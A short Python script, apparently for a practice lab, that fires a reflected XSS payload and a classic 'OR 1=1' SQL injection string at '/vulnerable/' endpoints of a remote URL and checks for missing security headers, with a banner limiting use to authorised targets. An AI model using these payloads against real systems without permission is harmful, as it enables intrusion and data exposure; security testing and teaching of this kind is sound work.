#!/usr/bin/env python3
"""
Attack Remote URLs - Para atacar instancias en la nube
Uso: python attack_remote.py https://tu-url.up.railway.app
"""

import requests
import sys
from urllib.parse import quote

GREEN = '\033[92m'
RED = '\033[91m'
YELLOW = '\033[93m'
BLUE = '\033[94m'
BOLD = '\033[1m'
END = '\033[0m'

def test_xss(base_url):
    """Prueba XSS remota"""
    payload = "<script>alert('XSS EXPLOITED!')</script>"
    url = f"{base_url}/vulnerable/xss-vulnerable?q={quote(payload)}"
    
    try:
        print(f"\n{BOLD}{BLUE}=== XSS TEST ==={END}")
        print(f"URL: {url}")
        response = requests.get(url, timeout=5, verify=False)
        
        if payload in response.text:
            print(f"{GREEN}✓ XSS VULNERABLE!{END}")
            return True
        else:
            print(f"{RED}✗ Not vulnerable{END}")
            return False
    except Exception as e:
        print(f"{RED}✗ Error: {str(e)}{END}")
        return False


def test_sqli(base_url):
    """Prueba SQL Injection remota"""
    payload = "1' OR '1'='1"
    url = f"{base_url}/vulnerable/user-profile?id={quote(payload)}"
    
    try:
        print(f"\n{BOLD}{BLUE}=== SQL INJECTION TEST ==={END}")
        print(f"URL: {url}")
        response = requests.get(url, timeout=5, verify=False)
        
        if 'Injected' in response.text or 'Hacker' in response.text:
            print(f"{GREEN}✓ SQL INJECTION VULNERABLE!{END}")
            return True
        else:
            print(f"{RED}✗ Not vulnerable{END}")
            return False
    except Exception as e:
        print(f"{RED}✗ Error: {str(e)}{END}")
        return False


def test_headers(base_url):
    """Escaneo de headers remotos"""
    critical_headers = [
        'Strict-Transport-Security',
        'X-Content-Type-Options',
        'X-Frame-Options',
        'Content-Security-Policy'
    ]
    
    try:
        print(f"\n{BOLD}{BLUE}=== HEADER SECURITY TEST ==={END}")
        print(f"URL: {base_url}/vulnerable/missing-headers")
        response = requests.head(f"{base_url}/vulnerable/missing-headers", timeout=5, verify=False)
        
        missing = 0
        for header in critical_headers:
            if header in response.headers:
                print(f"{GREEN}✓ {header}{END}")
            else:
                print(f"{RED}✗ MISSING: {header}{END}")
                missing += 1
        
        print(f"\n{YELLOW}Missing: {missing}/{len(critical_headers)}{END}")
        return missing > 0
    except Exception as e:
        print(f"{RED}✗ Error: {str(e)}{END}")
        return False


def main():
    if len(sys.argv) < 2:
        print(f"{BOLD}{RED}")
        print("""
        ╔════════════════════════════════════════════════════╗
        ║          REMOTE ATTACK TESTER                      ║
        ║                                                    ║
        ║ ⚠️  Only attack systems you own or have           ║
        ║     explicit written permission to test           ║
        ╚════════════════════════════════════════════════════╝
        """)
        print(f"{END}")
        print(f"{BOLD}Uso:{END}")
        print(f"  python attack_remote.py https://tu-url.up.railway.app")
        print(f"  python attack_remote.py https://tu-url.up.railway.app xss")
        print(f"  python attack_remote.py https://tu-url.up.railway.app sqli\n")
        sys.exit(1)
    
    base_url = sys.argv[1].rstrip('/')
    attack_type = sys.argv[2].lower() if len(sys.argv) > 2 else "all"
    
    print(f"\n{BOLD}{BLUE}Target: {base_url}{END}\n")
    
    results = {}
    
    if attack_type in ["all", "xss"]:
        results['XSS'] = test_xss(base_url)
    
    if attack_type in ["all", "sqli"]:
        results['SQLi'] = test_sqli(base_url)
    
    if attack_type in ["all", "headers"]:
        results['Headers'] = test_headers(base_url)
    
    # Resumen
    print(f"\n{BOLD}{BLUE}=== SUMMARY ==={END}")
    for test, result in results.items():
        status = f"{GREEN}VULNERABLE{END}" if result else f"{RED}Secure{END}"
        print(f"{test}: {status}")


if __name__ == '__main__':
    main()
